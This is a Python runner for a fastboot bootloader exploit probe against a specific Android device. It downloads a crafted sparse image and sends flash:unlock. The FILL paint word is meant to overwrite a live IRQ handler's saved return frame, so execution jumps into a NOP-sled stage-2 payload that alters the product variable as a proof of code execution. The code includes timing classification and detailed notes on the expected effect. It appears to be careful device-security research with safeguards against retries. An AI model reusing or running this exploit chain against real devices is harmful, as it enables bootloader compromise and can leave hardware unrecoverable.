#!/usr/bin/env python3
"""One-shot v10 runner: IRQ-return frame hijack probe.

A live invocation performs one download, one ``flash:unlock``, one bounded
GET_STATUS burst stopped by its first timeout (or by count_exhausted if the
paint never reaches its end because stage-2 took over), reads that flash
response, and—only if the same fastboot session remains usable—issues one
``getvar:product``. It never retries, reopens USB, reboots, restores, or
sends an unlisted follow-up command.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import time
from pathlib import Path

import run_product_oracle_v3 as v3

ROOT = Path(__file__).resolve().parent
OUT = ROOT / "generated"
RUNS = ROOT / "device-runs"
MANIFEST_PATH = OUT / "product-oracle-v10-hijack-manifest.json"
SERIAL = v3.SERIAL
PRODUCT = v3.PRODUCT
LK_BUILD = v3.LK_BUILD
CARRIER_GPT_SHA256 = v3.CARRIER_GPT_SHA256
KAERU_SHA256 = v3.KAERU_SHA256
TARGET_MEID_SHA256 = v3.TARGET_MEID_SHA256
BASELINE_MARKER_SHA256 = v3.BASELINE_MARKER_SHA256
ACKS = {
    "negative": "SEND-PRODUCT-ORACLE-V10-HIJACK-MATCHED-NEGATIVE-NO-RETRY",
    "positive": "SEND-PRODUCT-ORACLE-V10-HIJACK-POSITIVE-NO-RETRY",
}
EXPECTED = {"negative": "LIDAR", "positive": "LIDAT"}
FILL_WORD = 0x44FFF0B3


def digest(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def validate_artifact(case: str) -> tuple[dict, Path, bytes]:
    manifest = json.loads(MANIFEST_PATH.read_text())
    if manifest.get("version") != 10:
        raise RuntimeError("product-oracle manifest version mismatch")
    entry = manifest[case]
    artifact = Path(entry["sparse_path"])
    data = artifact.read_bytes()
    actual = digest(data)
    if len(data) != entry["sparse_size"] or actual != entry["sparse_sha256"]:
        raise RuntimeError(f"artifact pin mismatch: {artifact}")
    if actual in set(manifest["denied_sparse_hashes"]):
        raise RuntimeError("refusing a v1/v2/v3/v4 payload hash")
    if data[:4] != bytes.fromhex("3aff26ed"):
        raise RuntimeError("artifact is not Android sparse")
    if int.from_bytes(data[0x28:0x2C], "little") != FILL_WORD:
        raise RuntimeError("artifact FILL word mismatch")
    if data[0x60 + 0x52:0x60 + 0x54] != b"\x00\xbf":
        raise RuntimeError("artifact stage-2 entry is not the NOP sled")
    return manifest, artifact, data


def validate_carrier_report(path: Path, expected_sha256: str, not_before_unix: float) -> dict[str, object]:
    report = v3.validate_carrier_report(path, expected_sha256, not_before_unix)
    report["freshness_mode"] = (
        "fresh_after_persistent_state_change"
        if not_before_unix > 0
        else "reused_clean_baseline"
    )
    return report


validate_burst = v3.validate_burst


def execute_once(
    transport: v3.base.Transport,
    data: bytes,
    count: int,
    timeout_ms: int,
    gap_us: int,
    start_delay_us: int,
) -> dict[str, object]:
    protocol = v3.base.FastbootProtocol(transport)
    result: dict[str, object] = {
        "identity": v3.base.identity(protocol, transport),
        "download": protocol.download(data),
        "flash_command": "flash:unlock",
        "flash_command_sent": False,
        "burst": [],
        "burst_stop_reason": None,
        "flash_response": None,
        "product_observation": None,
    }
    protocol.send_command("flash:unlock")
    result["flash_command_sent"] = True
    sent_ns = time.monotonic_ns()
    if start_delay_us:
        time.sleep(start_delay_us / 1_000_000)

    burst: list[dict[str, object]] = []
    for index in range(count):
        started_ns = time.monotonic_ns()
        event: dict[str, object] = {
            "index": index,
            "start_after_flash_us": round((started_ns - sent_ns) / 1000, 1),
        }
        try:
            response = transport.get_status(timeout_ms)
        except v3.base.TransportError as error:
            event.update({
                "result": "transport_error",
                "code": error.code,
                "detail": error.detail,
                "duration_us": round((time.monotonic_ns() - started_ns) / 1000, 1),
            })
            burst.append(event)
            result["burst_stop_reason"] = f"first_transport_error:{error.code}"
            break
        except Exception as error:
            event.update({
                "result": "error",
                "detail": repr(error),
                "duration_us": round((time.monotonic_ns() - started_ns) / 1000, 1),
            })
            burst.append(event)
            result["burst_stop_reason"] = "first_error"
            break
        else:
            event.update({
                "result": "completed",
                "response_hex": response.hex(),
                "duration_us": round((time.monotonic_ns() - started_ns) / 1000, 1),
            })
            burst.append(event)
        if gap_us:
            time.sleep(gap_us / 1_000_000)
    else:
        result["burst_stop_reason"] = "count_exhausted"
    result["burst"] = burst

    try:
        status, payload, infos = protocol.read_response(5_000)
        result["flash_response"] = {"status": status, "payload": payload, "info": infos}
    except Exception as error:
        result["flash_response"] = {"error": repr(error)}
        return result

    try:
        result["product_observation"] = {
            "status": "OKAY",
            "value": protocol.getvar("product"),
        }
    except Exception as error:
        result["product_observation"] = {"error": repr(error)}
    return result


def classify(case: str, result: dict[str, object]) -> str:
    burst = result.get("burst")
    if isinstance(burst, list):
        for event in burst:
            if isinstance(event, dict) and event.get("result") != "completed":
                failed_us = event.get("start_after_flash_us")
                if isinstance(failed_us, (int, float)) and failed_us < 5000:
                    return "V10_EARLY_DEATH_HIJACK_OR_FAULT"
                break
    if result.get("burst_stop_reason") == "count_exhausted":
        return "V10_BURST_SURVIVED_PAINT_END_STAGE2_ALIVE"
    response = result.get("flash_response")
    if isinstance(response, dict):
        status = response.get("status")
        payload = response.get("payload")
        if status == "FAIL" and payload == EXPECTED[case]:
            return (
                "POSITIVE_PC_PROOF_DIRECT_RESPONSE"
                if case == "positive"
                else "MATCHED_NEGATIVE_DIRECT_RESPONSE"
            )
    observation = result.get("product_observation")
    if not isinstance(observation, dict) or observation.get("status") != "OKAY":
        return "NO_OBSERVATION"
    value = observation.get("value")
    if case == "positive" and value == "LIDAT":
        return "POSITIVE_PC_PROOF"
    if case == "negative" and value == "LIDAR":
        return "MATCHED_NEGATIVE_RETURNED"
    return f"UNEXPECTED_PRODUCT:{value}"


def operation_card(case: str, artifact: Path, data: bytes, args: argparse.Namespace) -> dict[str, object]:
    return {
        "case": case,
        "artifact": str(artifact),
        "bytes": len(data),
        "sha256": digest(data),
        "exact_operation": [
            f"download exactly {len(data)} bytes to stock fastboot RAM",
            "issue exactly one flash:unlock against the pinned 1 MiB temporary unlock mapping",
            (
                f"after {args.start_delay_us} us, issue up to {args.burst_count} device GET_STATUS "
                f"transfers, stopping on the first timeout/error; timeout {args.control_timeout_ms} ms, "
                f"gap {args.burst_gap_us} us"
            ),
            "read only that flash command's response with a 5 s bound",
            "classify a burst that survives past the 47-49 ms paint end as the hijack signal; "
            "an early transport timeout (<5 ms) is the masked-IRQ or fault signature",
            "close USB; no reopen, retry, reboot, storage read, restore, or other follow-up",
        ],
        "expected_effect": (
            "the FILL paint (word 0x44FFF0B3) crosses the live IRQ handler's saved frame on the "
            "interrupted thread stack; the handler's ldmia ... {pc}^ pops the painted PSR/return "
            "address, so PC = CPSR = 0x44FFF0B3 (Thumb, SVC, IRQ masked); payload offset 0x52 "
            "(0x44FFF0B2) absorbs the residual IT state with NOPs, mutates the retained product "
            "byte and re-enables IRQs so the EP0 burst survives"
        ),
        "success_discriminator": (
            "burst_stop_reason == count_exhausted (the 256-transfer burst outlives the 47-49 ms "
            "paint end because the fill loop stopped when stage-2 took the CPU) is the positive "
            "hijack signal; an early timeout (<5 ms) means either the hijack faulted before "
            "cpsie or the frame was not hit; the ordinary 49 ms wedge stays NO_OBSERVATION"
        ),
        "possible_wedge_behavior": (
            "if the painted frame is restored with a fault or the IT state is not absorbed, the "
            "device stops answering EP0 earlier than the usual 47-49 ms wedge; if no IRQ is "
            "in flight when the paint crosses the frame, the baseline wedge is observed"
        ),
        "brom_recovery_consequence": (
            "the temporary primary GPT remains active until separately restored; loss of fastboot may "
            "require manual BROM entry, but this runner performs no BROM operation or recovery"
        ),
        "expected_product": EXPECTED[case],
        "one_shot": True,
        "automatic_retry": False,
        "memory_oracle_only": True,
        "declared_same_session_product_observation": True,
        "automatic_unlisted_follow_up": False,
        "carrier_audit_policy": (
            "reuse a pinned exact-unit clean baseline for this exact RAM-only payload class; require a new "
            "audit after any observed or ambiguous persistent write, GPT/carrier activation or restore, "
            "identity mismatch, missing/corrupt baseline, or unexpected storage evidence"
        ),
        "candidate_order_policy": (
            "run the positive variant first for each materially new artifact; run its matched negative only "
            "after an interesting positive observation needs a specificity control"
        ),
        "required_ack": ACKS[case],
    }


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("case", choices=("negative", "positive"))
    parser.add_argument("--burst-count", type=int, default=256)
    parser.add_argument("--control-timeout-ms", type=int, default=2)
    parser.add_argument("--burst-gap-us", type=int, default=0)
    parser.add_argument("--start-delay-us", type=int, default=0)
    parser.add_argument("--carrier-report", type=Path)
    parser.add_argument("--carrier-report-sha256", default="")
    parser.add_argument("--carrier-report-not-before-unix", type=float, default=0.0)
    parser.add_argument("--run", action="store_true")
    parser.add_argument("--ack", default="")
    args = parser.parse_args()
    validate_burst(args.burst_count, args.control_timeout_ms, args.burst_gap_us, args.start_delay_us)
    _manifest, artifact, data = validate_artifact(args.case)
    card = operation_card(args.case, artifact, data, args)
    if not args.run:
        print(json.dumps(card, indent=2))
        print("HOST_ONLY_PREFLIGHT_OK: no USB access")
        return 0
    if args.ack != ACKS[args.case]:
        raise RuntimeError(f"refused: pass --ack {ACKS[args.case]}")
    if args.carrier_report is None or len(args.carrier_report_sha256) != 64:
        raise RuntimeError("live run requires a pinned clean --carrier-report and exact SHA-256")
    carrier = validate_carrier_report(
        args.carrier_report, args.carrier_report_sha256, args.carrier_report_not_before_unix
    )

    run = RUNS / f"{time.strftime('%Y%m%dT%H%M%SZ')}-product-oracle-v10-hijack-{args.case}"
    run.mkdir(parents=True, exist_ok=False)
    (run / "operation.json").write_text(json.dumps({**card, "carrier_report": carrier}, indent=2) + "\n")
    started_wall = time.time()
    transport = None
    result: dict[str, object]
    try:
        transport = v3.base.LibusbTransport(SERIAL)
        result = execute_once(
            transport, data, args.burst_count, args.control_timeout_ms,
            args.burst_gap_us, args.start_delay_us,
        )
    except Exception as error:
        result = {"error": repr(error)}
    finally:
        if transport is not None:
            transport.close()
    result.update({
        "case": args.case,
        "classification": classify(args.case, result),
        "artifact": str(artifact),
        "bytes": len(data),
        "sha256": digest(data),
        "started_unix": started_wall,
        "duration_s": round(time.time() - started_wall, 6),
        "carrier_report": carrier,
        "automatic_retry": False,
        "memory_oracle_only": True,
        "declared_same_session_product_observation": True,
        "automatic_unlisted_follow_up": False,
    })
    (run / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    print(json.dumps(result, indent=2))
    print(f"ONE_SHOT_COMPLETE_NO_RETRY evidence={run}")
    return 1 if "error" in result else 0


if __name__ == "__main__":
    raise SystemExit(main())
